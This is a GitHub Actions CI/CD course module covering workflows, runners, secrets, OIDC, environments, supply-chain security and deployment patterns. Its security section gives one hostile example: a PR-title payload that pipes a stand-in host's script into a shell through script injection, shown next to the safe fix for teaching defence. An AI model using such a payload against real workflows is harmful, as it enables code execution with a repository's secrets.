# GitHub Actions for CI/CD — Technical Background

> **Purpose of this document.** This is the theory module of a hands-on GitHub Actions course focused on Continuous Integration (CI) and Continuous Delivery/Deployment (CD). It is written to be used as a single source for an AI notebook (Google NotebookLM) that will generate a video lecture, an audio overview, slides and a quiz. It explains concepts in full sentences, defines every term, and ends with a glossary and a list of key facts. Hands-on material lives in the other modules (lab setup, how-tos, examples, drills).
>
> **Audience.** Engineers who are comfortable with Git, Docker and YAML and have seen some CI before, but are new to GitHub Actions.
>
> **Version baseline.** GitHub.com (cloud) as of November 2026. Action versions mentioned are the current major versions at that date; they change regularly.

---

## 1. CI/CD in one page

### 1.1 Continuous Integration

**Continuous Integration (CI)** is the practice of merging every developer's changes into a shared main branch frequently — at least daily — and verifying each change automatically. "Verifying" means at minimum: the code builds, the tests pass, and quality checks (linters, type checks, security scans) succeed. The goals are fast feedback, small changes, and a main branch that is always in a working state.

A CI system runs a **pipeline** whenever something happens in the repository — typically a push or a pull request. If the pipeline fails, the change is not merged.

### 1.2 Continuous Delivery and Continuous Deployment

- **Continuous Delivery** means every change that passes CI produces a **releasable artifact** (a container image, a package, a static site bundle) that *could* be deployed to production at any time with a push of a button. A human decides when.
- **Continuous Deployment** goes one step further: every change that passes the pipeline is deployed to production automatically, without a human gate.

Both are abbreviated **CD**. Most organizations practice continuous delivery with automatic deployment to non-production environments (for example *staging*) and a gated, often manual, promotion to *production*.

### 1.3 Key CD principles used throughout this course

1. **Build once, deploy many.** Build an artifact one time, identify it by an immutable reference (a commit SHA, an image **digest**), and promote that same artifact through environments. Never rebuild for production.
2. **Environments as stages.** Development → staging → production, each with its own configuration, secrets and protection rules.
3. **Short-lived credentials.** Pipelines should obtain temporary cloud credentials at run time rather than storing long-lived keys.
4. **Everything as code.** Pipelines, infrastructure and deployment manifests live in Git and are reviewed like application code.
5. **Push vs. pull deployment.** In *push-based* CD the pipeline connects to the target and changes it. In *pull-based* CD (**GitOps**) the pipeline only updates a desired-state description in Git, and an agent inside the target environment pulls and applies it.

---

## 2. What GitHub Actions is

**GitHub Actions** is the automation platform built into GitHub. It was introduced in 2018 and became generally available with CI/CD support in November 2019. Because it is built into GitHub, it reacts natively to everything that happens in a repository — pushes, pull requests, issues, releases, comments, schedules — and has first-class access to GitHub's APIs, packages and security features.

GitHub Actions is used for:

- **CI** — build, test, lint and scan every change.
- **CD** — publish artifacts and deploy them to clouds, Kubernetes, or GitHub Pages.
- **Repository automation** — label issues, manage releases, update dependencies, sync files.

GitHub reported that, after a 2025 re-architecture of the Actions backend, the platform handles over 70 million jobs per day.

---

## 3. The core building blocks

GitHub Actions has a small vocabulary. Understanding exactly how these pieces relate is the most important step.

### 3.1 Workflow

A **workflow** is an automated process defined in a YAML file in the directory `.github/workflows/` of a repository. A repository can have many workflows, for example `ci.yml`, `release.yml`, `deploy.yml`. Each workflow declares **when** it runs (its triggers) and **what** it does (its jobs).

### 3.2 Event (trigger)

An **event** is something that happens and can start a workflow. It is declared under the `on:` key. Important events for CI/CD:

| Event | When it fires | Typical use |
|---|---|---|
| `push` | Commits pushed to a branch or tag | CI on main, deploy on main or on tags |
| `pull_request` | A PR is opened, updated (synchronize), reopened | CI checks before merge |
| `pull_request_target` | Like `pull_request`, but runs in the context of the **base** repository with access to secrets | Rare, dangerous; see section 10 |
| `workflow_dispatch` | Manually from the UI, CLI or API, with typed inputs | Manual deploys, maintenance jobs |
| `workflow_call` | Called by another workflow | Reusable workflows |
| `workflow_run` | Another workflow finished | Chaining workflows |
| `release` | A GitHub Release is published | Production deploys, package publishing |
| `schedule` | A cron expression (optionally in a time zone) | Nightly builds, scans |
| `merge_group` | A merge queue tests a group of PRs | Merge queues |
| `repository_dispatch` | An external system calls the API | Cross-repo or external triggers |

Events can be filtered: by branch (`branches`, `branches-ignore`), by tag (`tags`), and by changed files (`paths`, `paths-ignore`). Path filters are essential in **monorepos**, where one repository contains several services.

### 3.3 Job

A **job** is a set of steps that runs on **one runner** (one machine). A workflow has one or more jobs.

- By default, jobs run **in parallel**.
- `needs:` creates dependencies between jobs, forming a **directed acyclic graph (DAG)**: `deploy` needs `build`, which needs `test`.
- Each job starts on a **fresh machine**. Nothing on disk is shared between jobs automatically; data must be passed explicitly (section 5).
- A job can be skipped with an `if:` condition, can have a `timeout-minutes`, and can target an **environment** (section 7).

### 3.4 Step

A **step** is a single task inside a job. Steps run **sequentially** on the same runner and share its file system. A step is either:

- a **`run` step** — a shell command or script (`bash` on Linux/macOS by default, PowerShell on Windows), or
- a **`uses` step** — an **action**, a reusable unit of automation.

Since mid-2026 steps can also run concurrently inside a job: `background: true` starts a step asynchronously, `wait` / `wait-all` waits for background steps, `cancel` stops one, and `parallel:` runs a group of steps side by side. This is useful for starting a service and running tests against it, or running independent builds in one job. A job can run up to 10 background steps at once, and they all share the same machine.

### 3.5 Action

An **action** is a packaged, reusable step, referenced with `uses: owner/repo@ref`. Examples: `actions/checkout` (clone the repository), `actions/setup-node` (install Node.js), `docker/build-push-action` (build and push an image), `aws-actions/configure-aws-credentials` (authenticate to AWS). Thousands of actions are published in the **GitHub Marketplace**.

There are three types of action:

| Type | Implemented as | Runs | Good for |
|---|---|---|---|
| **JavaScript action** | Node.js code (`runs.using: node24`) | Directly on the runner, fast | Logic, API calls, cross-platform |
| **Docker container action** | A Dockerfile or image | In a container (Linux runners only) | Tools with complex dependencies |
| **Composite action** | A list of steps in `action.yml` | Inline in the calling job | Bundling repeated setup steps |

Every action has a metadata file `action.yml` that declares its **inputs**, **outputs** and how it runs.

### 3.6 Runner

A **runner** is the machine that executes a job. A small agent program, the **runner application**, connects to GitHub, receives jobs, runs them and streams logs back.

- **GitHub-hosted runners** — virtual machines managed by GitHub, created fresh for every job and destroyed afterwards. Images: `ubuntu-latest` (Ubuntu 24.04), `ubuntu-24.04-arm`, `windows-latest`, `macos-latest`. They come with many preinstalled tools (Docker, Node, Python, cloud CLIs).
- **Larger runners** — GitHub-hosted machines with more CPU and memory, static IP options and GPU options, for Team and Enterprise plans.
- **Self-hosted runners** — machines you operate (VMs, bare metal, your laptop, Kubernetes pods) running the runner application. Used for special hardware, private network access, or cost control. They must run at least the minimum supported runner version (2.329.0 since mid-2026).
- **Actions Runner Controller (ARC)** — a Kubernetes operator from GitHub that runs self-hosted runners as pods in **runner scale sets**, scaling from zero on demand and creating an **ephemeral** pod per job.

A job chooses its runner with `runs-on:` — a label (`ubuntu-latest`), a runner group, or an ARC scale set name.

### 3.7 Putting it together

```yaml
name: CI                       # workflow
on:                            # events
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read               # what the automatic token may do
jobs:
  test:                        # job 1
    runs-on: ubuntu-latest     # runner
    steps:
      - uses: actions/checkout@v7        # action step
      - uses: actions/setup-python@v7
        with:
          python-version: "3.13"
      - run: pip install -r requirements.txt   # run step
      - run: pytest
  build:                       # job 2
    needs: test                # runs after test
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: docker build -t app .
```

---

## 4. The workflow language

### 4.1 YAML structure

Top-level keys of a workflow: `name`, `run-name` (a dynamic title for each run), `on`, `permissions`, `env`, `defaults`, `concurrency`, and `jobs`. Since September 2025 workflows support **YAML anchors and aliases** (`&name` and `*name`) to reuse blocks of configuration within a file.

### 4.2 Expressions and contexts

Values can be computed with **expressions**: `${{ <expression> }}`. Expressions read from **contexts** — structured data available at run time:

| Context | Contains |
|---|---|
| `github` | Event data, repository, ref, SHA, actor, event payload (`github.event`) |
| `env` | Environment variables defined in the workflow |
| `vars` | Configuration **variables** (non-secret) defined in repository/organization/environment settings |
| `secrets` | Encrypted **secrets** |
| `inputs` | Inputs of `workflow_dispatch` or `workflow_call` |
| `matrix` | Current matrix combination |
| `needs` | Outputs and results of jobs this job depends on |
| `steps` | Outputs and outcomes of previous steps in the job |
| `job`, `runner`, `strategy` | Information about the current job, runner and matrix strategy |

Expressions support operators (`==`, `&&`, `||`, `!`), and functions such as `contains()`, `startsWith()`, `format()`, `join()`, `toJSON()`, `fromJSON()`, `hashFiles()`, and, since January 2026, `case()` for if/else-if/switch-style logic. **Status functions** control conditional execution: `success()` (default), `failure()`, `always()`, `cancelled()`.

`if:` conditions on jobs and steps use expressions; on `if:` the `${{ }}` wrapper is optional.

### 4.3 Environment files and commands

Steps communicate with the runner by writing to special files whose paths are in environment variables:

- `$GITHUB_OUTPUT` — set a **step output**: `echo "version=1.2.3" >> "$GITHUB_OUTPUT"`.
- `$GITHUB_ENV` — set an environment variable for later steps.
- `$GITHUB_PATH` — add a directory to `PATH` for later steps.
- `$GITHUB_STEP_SUMMARY` — append Markdown to the **job summary** shown on the run page.

**Workflow commands** printed to the log create **annotations** (`::error file=app.py,line=10::message`, `::warning::`, `::notice::`), group log lines (`::group::`), and **mask** values (`::add-mask::`).

### 4.4 Matrix strategy

A **matrix** runs the same job for every combination of variables:

```yaml
strategy:
  fail-fast: false
  max-parallel: 4
  matrix:
    python: ["3.12", "3.13", "3.14"]
    os: [ubuntu-latest, ubuntu-24.04-arm]
    include:
      - python: "3.14"
        experimental: true
    exclude:
      - python: "3.12"
        os: ubuntu-24.04-arm
```

The matrix can also be **dynamic**: a previous job outputs a JSON list (for example the services changed in a monorepo) and the next job uses `matrix: ${{ fromJSON(needs.detect.outputs.services) }}`. A matrix can produce up to 256 jobs per workflow run.

### 4.5 Concurrency

`concurrency:` ensures only one run (or job) with the same **group** key runs at a time. With `cancel-in-progress: true`, a new run cancels the older one — ideal for PR CI where only the latest commit matters. For deployments, `cancel-in-progress: false` queues runs so a deployment is never interrupted midway.

```yaml
concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true
```

### 4.6 Scheduling details

`schedule` uses cron syntax in UTC by default; since March 2026 a `timezone` field (IANA name such as `Asia/Jerusalem`) runs the schedule in local time. Scheduled runs are best-effort and can be delayed at busy times; they run on the default branch.

---

## 5. Moving data through a pipeline

Because each job runs on a fresh machine, sharing data is explicit. There are four mechanisms, each for a different purpose.

| Mechanism | Scope | Use for | Not for |
|---|---|---|---|
| **Step outputs** (`$GITHUB_OUTPUT`) | Within a job | Small strings: a version, a tag, a flag | Files |
| **Job outputs** (`jobs.<id>.outputs`) | Between jobs (via `needs`) | Small strings: an image digest, a list of services | Files |
| **Artifacts** (`actions/upload-artifact` / `download-artifact`) | Between jobs, and downloadable after the run | Build outputs, test reports, coverage, plan files | Speeding up builds |
| **Cache** (`actions/cache`, or built into setup actions) | Between **runs** | Dependencies (`~/.npm`, pip cache), build caches | Passing build results between jobs |

Key facts:

- **Artifacts** are retained for a configurable period (default 90 days for public repositories), are immutable once uploaded, and are identified by name within a run.
- **Caches** are keyed (for example `npm-${{ hashFiles('**/package-lock.json') }}`), with fallback `restore-keys`. A cache created on a branch is visible to that branch and its child branches; caches from the default branch are visible to all branches. Caches are **read-only on untrusted triggers** (a 2026 hardening against cache poisoning). Since late 2025 repositories can use more than the old 10 GB cache limit.
- Setup actions such as `actions/setup-node` (`cache: npm`) and `actions/setup-python` (`cache: pip`) include caching.
- **Docker layer caching** is done with BuildKit cache backends; `type=gha` stores layers in the Actions cache.

---

## 6. Configuration, secrets and the GITHUB_TOKEN

### 6.1 Variables and secrets

- **Variables** (`vars.NAME`) — non-sensitive configuration, visible in logs. Defined at organization, repository or environment level.
- **Secrets** (`secrets.NAME`) — encrypted values, **masked** in logs, not passed to workflows triggered from forks. Defined at organization, repository or environment level.
- Precedence: environment > repository > organization.
- Secrets are never available to `if:` expressions directly; pass them through `env` if needed.

The 2026 security roadmap separates code contribution from credential management (write access alone no longer lets someone manage secrets) and introduces **scoped secrets** bound to specific repositories, branches, environments or trusted reusable workflows.

### 6.2 The GITHUB_TOKEN

At the start of every job GitHub creates a short-lived **installation access token**, available as `secrets.GITHUB_TOKEN` (or `github.token`). It authenticates to the GitHub API, GitHub Packages (GHCR) and Git on behalf of the workflow, and expires when the job ends (or after 24 hours at most).

Its scopes are controlled by the **`permissions:`** key at workflow or job level:

```yaml
permissions:
  contents: read        # read code
  packages: write       # push to GHCR
  id-token: write       # request an OIDC token (section 6.3)
  pull-requests: write  # comment on PRs
  attestations: write   # create artifact attestations
```

Best practice: set the repository's default to **read-only**, declare `permissions: {}` (none) or minimal read permissions at the top of each workflow, and grant write permissions only to the jobs that need them. Scopes you do not list are set to `none` once you declare a `permissions` block.

Two important behaviors:

1. **Events created with the GITHUB_TOKEN do not trigger new workflow runs** (except `workflow_dispatch` and `repository_dispatch`). This prevents infinite loops — for example a workflow that commits to a branch will not retrigger CI on that commit.
2. On pull requests **from forks**, the token is read-only and secrets are not provided.

### 6.3 OIDC: keyless authentication to clouds

**OpenID Connect (OIDC)** lets a workflow prove its identity to a cloud provider and receive **temporary credentials** without any stored secret.

1. The job requests a signed JSON Web Token (JWT) from GitHub's OIDC provider (`token.actions.githubusercontent.com`). This requires `permissions: id-token: write`.
2. The token contains **claims** describing the run: `repository`, `ref`, `environment`, `workflow_ref`, `actor`, and the **subject** (`sub`) claim, for example `repo:my-org/my-repo:environment:production` or `repo:my-org/my-repo:ref:refs/heads/main`.
3. The cloud provider (AWS, Azure, Google Cloud, HashiCorp Vault, etc.) is configured to **trust** GitHub's OIDC issuer and to accept tokens only with specific claims.
4. An action such as `aws-actions/configure-aws-credentials` exchanges the token for short-lived credentials (`AssumeRoleWithWebIdentity` in AWS).

The **trust policy** is the real security boundary: binding a production role to `environment:production` means only jobs that passed the production environment's protection rules can assume it. Wildcards such as `repo:my-org/*` are dangerous.

---

## 7. Environments and deployments

An **environment** is a named deployment target configured in repository settings (for example `staging`, `production`). A job declares it with:

```yaml
jobs:
  deploy:
    environment:
      name: production
      url: ${{ steps.deploy.outputs.url }}
```

Environments provide:

- **Environment secrets and variables** — available only to jobs that reference the environment.
- **Protection rules**:
  - **Required reviewers** — up to six people or teams; one must approve before the job starts (optionally preventing self-review).
  - **Wait timer** — a delay before the job starts.
  - **Deployment branches and tags** — only specified branches/tags (for example `main` or `v*` tags) may deploy.
  - **Custom deployment protection rules** — GitHub Apps that approve or reject deployments based on external signals (monitoring, change management).
- **Deployment history** — every deployment is recorded with status and URL, visible in the repository's Deployments view.
- **OIDC subject** — the environment name appears in the OIDC token, so cloud trust can be bound to it.

Since March 2026 an environment can be used with `deployment: false`, giving access to its secrets and variables without recording a deployment — useful for jobs that only need environment configuration.

Availability note: on **GitHub Free**, required reviewers and some protection rules are available for **public** repositories; private repositories need a paid plan for full environment protection.

---

## 8. Reuse: reusable workflows, composite actions and custom actions

As the number of repositories and pipelines grows, duplication becomes the main maintenance problem. GitHub Actions offers three reuse levels.

### 8.1 Reusable workflows

A **reusable workflow** is a whole workflow with `on: workflow_call`, defining typed `inputs`, `secrets` and `outputs`. A caller uses it **as a job**:

```yaml
jobs:
  build-api:
    uses: ./.github/workflows/_build-image.yml       # same repo
    # or: my-org/platform/.github/workflows/build.yml@v3
    with:
      context: services/api
    secrets: inherit
```

Facts:

- A reusable workflow contains **jobs** (possibly many, each with its own runner and environment).
- Callers can pass secrets explicitly or with `secrets: inherit`.
- Nesting up to 10 levels, up to 50 reusable workflow calls per run (since late 2025).
- Reusable workflows are the standard way for a **platform team** to provide "golden pipelines" to many repositories.
- In the OIDC token, the `job_workflow_ref` claim identifies the reusable workflow, so cloud trust can require that deployments run only through an approved central workflow.

### 8.2 Composite actions

A **composite action** bundles several **steps** into one `uses:` step. It runs inside the caller's job, on the caller's runner. Use it for repeated setup sequences ("checkout, install Python, install dependencies with cache").

### 8.3 Reusable workflow vs. composite action

| | Reusable workflow | Composite action |
|---|---|---|
| Unit | Jobs | Steps |
| Called with | `jobs.<id>.uses` | `steps[*].uses` |
| Own runner, environment, permissions | Yes | No (uses caller's) |
| Can access secrets directly | Via `secrets:` | Only via inputs |
| Logs | Separate jobs | Inside the caller's step |
| Best for | Whole pipelines, deployments | Shared setup and small tasks |

### 8.4 Custom actions

When no Marketplace action fits, teams write their own **JavaScript**, **Docker** or **composite** actions. JavaScript actions use the `@actions/core` and `@actions/github` toolkit libraries (or plain Node.js) and run on a declared Node runtime (`node24` is current). Actions published to the Marketplace should follow **semantic versioning**, with release tags (`v1.2.3`) and a moving major tag (`v1`). Workflow templates (including **non-public templates** shared through an organization's `.github` repository) help teams start new workflows consistently.

---

## 9. Runners in depth

### 9.1 GitHub-hosted runners

- Fresh, isolated VM per job, so no state leaks between jobs.
- Standard Linux runners (x64 and arm64), Windows and macOS (Apple silicon).
- **Larger runners** for more CPU/RAM/GPU, with optional static IP ranges.
- **Custom images** (preview from late 2025; layered images in 2026) let organizations preinstall tools.
- Since October 2026 GitHub-hosted runners use **multi-cloud compute** for reliability.

### 9.2 Self-hosted runners

Reasons to self-host: access to private networks (a deployment target with no public endpoint), special hardware (GPUs, ARM boards), compliance, very high volume, or large caches kept warm on disk.

Risks and responsibilities:

- You own patching, scaling, monitoring and cleanup.
- A **persistent** runner keeps files, credentials and processes between jobs; a malicious job can poison later jobs. Prefer **ephemeral** runners (one job per runner, then destroyed).
- **Never use self-hosted runners for public repositories** that accept pull requests from forks — anyone could run code on your machine.
- Runners must be updated; GitHub publishes deprecation dates for runner versions and enforces minimum versions with brownouts.

### 9.3 Actions Runner Controller (ARC)

ARC runs runners on Kubernetes:

- A **controller** (Helm chart `gha-runner-scale-set-controller`) watches GitHub for queued jobs.
- One or more **runner scale sets** (Helm chart `gha-runner-scale-set`) define the runner pod template, minimum and maximum runners, and the GitHub scope (repository, organization or enterprise).
- When a job targets the scale set (`runs-on: <scale-set-name>`), ARC creates an **ephemeral runner pod**, runs the job, and deletes the pod.
- Runners authenticate with a **GitHub App** (recommended) or a personal access token.
- Container builds inside ARC need a mode such as Docker-in-Docker (`dind`) or the Kubernetes container mode.

### 9.4 Cost

- **Public repositories**: standard GitHub-hosted runners are free.
- **Private repositories**: each plan includes free minutes per month (for example 2,000 on GitHub Free), then per-minute billing. Linux is cheapest; Windows and macOS minutes cost more.
- On 1 January 2026 GitHub **reduced hosted-runner prices** by up to 39%.
- GitHub announced a $0.002/minute platform charge for **self-hosted** runner usage starting March 2026, then **postponed** it to re-evaluate; as of November 2026 no new date had been announced.
- Cost levers: path filters, concurrency cancellation, caching, timeouts, right-sized runners, and avoiding unnecessary matrix combinations.

---

## 10. Security of CI/CD pipelines

Pipelines hold the keys to production: cloud credentials, signing keys, package publishing tokens. Attackers increasingly target CI/CD — notable incidents include the 2025 compromise of the popular `tj-actions/changed-files` action, whose tags were re-pointed to malicious code that dumped secrets from thousands of repositories' workflow logs. Security is therefore a core CI/CD skill, not an add-on.

### 10.1 Least privilege for the GITHUB_TOKEN

Default to read-only, declare permissions per job, and never grant `write-all`.

### 10.2 Third-party actions are code you run with your secrets

- Prefer actions from verified publishers and well-maintained projects.
- **Pin to a full commit SHA**, not a mutable tag: `uses: actions/checkout@<40-char-sha> # v7.0.1`. A tag can be moved to malicious code; a SHA cannot.
- **Workflow lockfiles** (generally available since 28 October 2026): the `gh actions-lock` CLI extension generates `.github/workflows/actions.lock`, which records the exact commit of every action **and its transitive dependencies**. Actions then runs the recorded commit regardless of where tags point; a "Require lockfile" policy can enforce adoption, and Dependabot updates lockfile entries automatically.
- Organization **Actions policies** can allow only specific actions, block actions, and require SHA pinning (since August 2025).
- **Dependabot** can update action versions (ecosystem `github-actions`).

### 10.3 Untrusted input and script injection

Values such as PR titles, branch names, issue bodies and commit messages are **attacker-controlled**. Interpolating them directly into a `run:` script is a **script injection** vulnerability:

```yaml
# VULNERABLE — a PR titled  "; curl evil.sh | sh #  executes code
- run: echo "Title: ${{ github.event.pull_request.title }}"

# SAFE — pass through an environment variable; the shell treats it as data
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $TITLE"
```

### 10.4 Pull requests from forks ("pwn requests")

- `pull_request` runs fork code **without secrets** and with a read-only token — safe for CI.
- `pull_request_target` runs in the **base repository's** context **with secrets** and a write token. If such a workflow checks out and executes the fork's code, an attacker controls a privileged job. This pattern is called a **pwn request**.
- 2026 hardening:
  - `actions/checkout` v7 (and, from 20 July 2026, backported to other supported majors on floating tags) **refuses to check out fork PR code** under `pull_request_target` (and `workflow_run` triggered by PRs) unless explicitly overridden with `allow-unsafe-pr-checkout`.
  - From **2 December 2026**, `pull_request_target` is **blocked by default in public repositories** unless an Actions event policy explicitly allows it (with brownouts on 9 and 16 November 2026).
- **Workflow execution protections** (GA September 2026) let administrators define actor rules (who may trigger workflows) and event rules (which events may start them), optionally scoped to specific workflow files, with an evaluate (audit) mode.
- Pull requests opened by `github-actions[bot]` trigger CI only after a collaborator approves the run.

### 10.5 Other hardening practices

- Use **environments with required reviewers** for production and bind cloud roles to them via OIDC.
- Use OIDC instead of stored cloud keys.
- Avoid printing secrets; remember that transformed secrets (base64, substrings) are not automatically masked.
- Treat **artifacts and caches** from untrusted runs as untrusted.
- Limit who can modify workflows with **CODEOWNERS** on `.github/workflows/` and rulesets.
- Use **ephemeral** self-hosted runners and never attach them to public repositories.
- Scan workflows with **actionlint** (correctness) and **zizmor** (security), and with **CodeQL**, which can analyze workflow files.
- The 2026 roadmap adds an **egress firewall** for GitHub-hosted runners (monitor and enforce modes) and an **Actions Data Stream** for near-real-time telemetry to S3 or Azure.

---

## 11. Software supply chain security

CI/CD is where software is built, so it is where trust in the software is established.

- **SBOM (Software Bill of Materials)** — a machine-readable list of components in an artifact (formats SPDX and CycloneDX), generated with tools such as Syft or by Docker BuildKit.
- **Provenance** — a signed statement of *how* an artifact was built: which repository, commit, workflow and runner. The **SLSA** framework (Supply-chain Levels for Software Artifacts) defines levels of build integrity.
- **Artifact attestations** — GitHub signs provenance and SBOM attestations with Sigstore, using the workflow's OIDC identity. The action `actions/attest` (v4; `actions/attest-build-provenance` is now a wrapper around it) creates them; required permissions are `id-token: write` and `attestations: write` (plus `artifact-metadata: write`). Consumers verify with `gh attestation verify`. Attestations are available for public repositories on all plans and for private repositories on GitHub Enterprise Cloud.
- **Code scanning** — CodeQL (`github/codeql-action`) and third-party SARIF uploads show security findings on PRs.
- **Dependency review** — `actions/dependency-review-action` blocks PRs that add vulnerable dependencies.
- **Dependabot** — automated dependency and security updates for languages, Docker base images and actions.
- **Secret scanning and push protection** — block commits containing credentials.

---

## 12. CD patterns with GitHub Actions

### 12.1 A reference pipeline

1. **PR CI** — lint, type-check, unit tests, build; required status checks gate the merge.
2. **Main CI** — same checks, then **build and publish** an image tagged with the commit SHA; generate SBOM and provenance; record the image **digest** as a job output.
3. **Deploy to staging** — automatically, using the digest, through the `staging` environment.
4. **Release** — a release tool (for example release-please) creates a versioned GitHub Release with a changelog.
5. **Deploy to production** — triggered by the release or a manual dispatch, gated by the `production` environment's required reviewers, deploying the **same digest** that passed staging.

### 12.2 Push-based deployment targets

- **Cloud services via OIDC**: AWS ECS, Lambda, S3; Azure Web Apps; Google Cloud Run. Providers publish official actions (for example `aws-actions/amazon-ecs-deploy-task-definition`).
- **Kubernetes**: `kubectl apply`, Helm or Kustomize, run from a GitHub-hosted runner (for public clusters) or a **self-hosted runner inside the network or cluster** (for private clusters, such as an ARC scale set).
- **GitHub-native targets**: **GitHub Pages** (static sites, via `actions/upload-pages-artifact` and `actions/deploy-pages`), **GitHub Packages/GHCR** (container images, npm, Maven), and **GitHub Releases** (binaries and notes).

### 12.3 Pull-based deployment: GitOps

In **GitOps**, Git is the single source of truth for the desired state of an environment. An agent in the cluster — **Argo CD** or **Flux** — continuously compares the cluster to Git and applies differences.

The role of GitHub Actions changes: CI builds and publishes the image, then **updates the manifest** (for example the image tag in a Kustomize file) in a GitOps repository or branch, by commit or pull request. Argo CD notices the change and syncs. Benefits: no cluster credentials in CI, automatic drift correction, full audit history in Git, easy rollback by reverting a commit.

### 12.4 Deployment strategies

- **Rolling update** — replace instances gradually (the default in ECS and Kubernetes).
- **Blue/green** — deploy a full new version alongside the old one and switch traffic.
- **Canary** — send a small share of traffic to the new version, then increase.
- **Rollback** — redeploy the previous digest; in GitOps, revert the commit. ECS's deployment circuit breaker can roll back automatically.

### 12.5 Release automation

- **Semantic Versioning (SemVer)**: MAJOR.MINOR.PATCH.
- **Conventional Commits**: commit messages like `feat:`, `fix:`, `feat!:` (breaking) that tools can parse.
- **release-please** (`googleapis/release-please-action@v4`) maintains a release PR with the next version and changelog; merging it creates a tag and GitHub Release. It supports monorepos through a manifest file, with per-path outputs such as `services/api--release_created`.
- Alternatives: semantic-release, Changesets, GoReleaser.

### 12.6 Monorepos

A **monorepo** holds several projects (for example a Python API and a Node frontend). Techniques:

- **Path filters** on triggers (`on.push.paths`) — run a workflow only when its project changes.
- **Change detection jobs** — compute changed projects (with `git diff` or an action such as `dorny/paths-filter`) and feed a **dynamic matrix**.
- **Required checks with path filters** need care: a skipped workflow does not report a status, which can block merges; a common pattern is a final "gate" job that always runs and summarizes results.

---

## 13. Observability and debugging

- **Run logs** per step, with grouping and timestamps; **job summaries** (Markdown) and **annotations** on files and lines.
- **Re-run** failed jobs or all jobs; **debug logging** by setting the secret or variable `ACTIONS_STEP_DEBUG=true` (step debug) and `ACTIONS_RUNNER_DEBUG=true` (runner diagnostics), or by choosing "Enable debug logging" when re-running.
- Skipped jobs show the evaluated `if:` expression with its runtime values (since January 2026).
- **Actions Performance Metrics** and usage metrics show durations, queue times and failure rates per workflow and job.
- The **GitHub CLI**: `gh run list`, `gh run watch`, `gh run view --log-failed`, `gh workflow run`.
- Editor support: the GitHub Actions extension provides autocomplete and validation for workflows and `action.yml` in VS Code, the web editor and other editors.
- Local tools: **actionlint** (static checker for workflow syntax, expressions and shell scripts), **zizmor** (security auditor), and **act** (runs workflows locally in Docker — useful for quick loops, but not identical to real runners).

---

## 14. GitHub Actions compared with other CI/CD systems

| Concept | GitHub Actions | GitLab CI | Jenkins |
|---|---|---|---|
| Pipeline file | `.github/workflows/*.yml` (many) | `.gitlab-ci.yml` (one, with includes) | `Jenkinsfile` (Groovy) |
| Unit of work | Job → steps | Job → script | Stage → steps |
| Reuse | Actions, reusable workflows | `include`, templates, components | Shared libraries, plugins |
| Execution agent | Runner | Runner | Agent/node |
| Ordering | `needs` DAG | `stages` + `needs` | Sequential stages, `parallel` |
| Secrets | Secrets, environments, OIDC | CI/CD variables, OIDC | Credentials plugin |
| Hosting | SaaS-first, self-hosted runners | SaaS or self-managed | Self-managed |

Strengths of GitHub Actions: native integration with GitHub events and security features, a huge Marketplace, free hosted runners for public repositories, OIDC and attestations built in. Weaknesses: YAML complexity at scale, supply-chain risk from third-party actions, and less control over the execution platform than self-managed systems.

---

## 15. Best practices

1. **Keep workflows small and purposeful** — separate CI, release and deploy workflows.
2. **Least privilege** — read-only default token, per-job permissions.
3. **Pin actions** to SHAs or use lockfiles; keep them updated with Dependabot.
4. **Never interpolate untrusted input into scripts**; use environment variables.
5. **Use OIDC** for cloud access; bind trust to environments and branches.
6. **Gate production** with environments, required reviewers and branch restrictions.
7. **Build once, deploy the digest** across environments.
8. **Cache dependencies** and use concurrency cancellation to save time and money.
9. **Set timeouts** on jobs (`timeout-minutes`) — the default is 6 hours.
10. **Make pipelines observable** with summaries, annotations and clear names.
11. **Reuse** through composite actions and reusable workflows rather than copy-paste.
12. **Lint and audit workflows** (actionlint, zizmor) in CI.
13. **Protect the workflow files** with CODEOWNERS and rulesets.
14. **Use ephemeral runners** when self-hosting.

### Common pitfalls

- Expecting files to be shared between jobs without artifacts.
- Using cache to pass build outputs between jobs (use artifacts).
- A workflow that pushes with `GITHUB_TOKEN` and expects another workflow to trigger — it will not.
- Forgetting `id-token: write` for OIDC, or `packages: write` for GHCR.
- Required status checks that never report because of path filters.
- Using `pull_request_target` with a checkout of the PR head.
- Floating tags (`@main`, `@v1`) on third-party actions.
- Secrets in `if:` conditions (not allowed) or echoed after transformation.
- Self-hosted runners on public repositories.
- Long-lived cloud keys stored as secrets.

---

## 16. Glossary

- **Action** — reusable step packaged with an `action.yml`; JavaScript, Docker or composite.
- **Actions Runner Controller (ARC)** — Kubernetes operator for autoscaling, ephemeral self-hosted runners.
- **actionlint** — static checker for workflow files.
- **Annotation** — an error/warning/notice attached to a file and line in the run UI.
- **Artifact** — a file or set of files uploaded from a job, shared between jobs and downloadable after the run.
- **Artifact attestation** — a signed provenance or SBOM statement about an artifact, verifiable with `gh attestation verify`.
- **Cache** — stored files (usually dependencies) reused across workflow runs, identified by a key.
- **Composite action** — an action that bundles several steps.
- **Concurrency group** — a key that limits simultaneous runs or jobs.
- **Context** — structured run-time data available in expressions (`github`, `secrets`, `needs`…).
- **Continuous Delivery / Deployment** — always-releasable artifacts / automatic deployment to production.
- **Continuous Integration** — frequent merges verified by automated builds and tests.
- **Digest** — the content hash identifying a container image (`sha256:…`), immutable unlike tags.
- **Environment** — a deployment target with its own secrets, variables and protection rules.
- **Ephemeral runner** — a runner used for one job and then destroyed.
- **Event** — an occurrence that triggers a workflow.
- **Expression** — `${{ }}` syntax evaluated at run time.
- **GHCR** — GitHub Container Registry (`ghcr.io`).
- **GitOps** — pull-based deployment where an in-cluster agent applies the state stored in Git.
- **GITHUB_TOKEN** — automatic, short-lived token for each job, scoped by `permissions`.
- **Job** — set of steps that runs on one runner.
- **Job summary** — Markdown shown on a run's summary page.
- **Lockfile (workflow)** — `.github/workflows/actions.lock`, pinning actions and transitive dependencies to commits.
- **Matrix** — strategy running a job for each combination of variables.
- **OIDC** — OpenID Connect; keyless federation from workflows to cloud providers.
- **Provenance** — signed record of how an artifact was built.
- **Pwn request** — exploiting `pull_request_target` workflows that run untrusted fork code with secrets.
- **release-please** — tool that automates versioning, changelogs and releases from Conventional Commits.
- **Required status check** — a check that must pass before a PR can merge.
- **Reusable workflow** — a workflow with `on: workflow_call`, used as a job by other workflows.
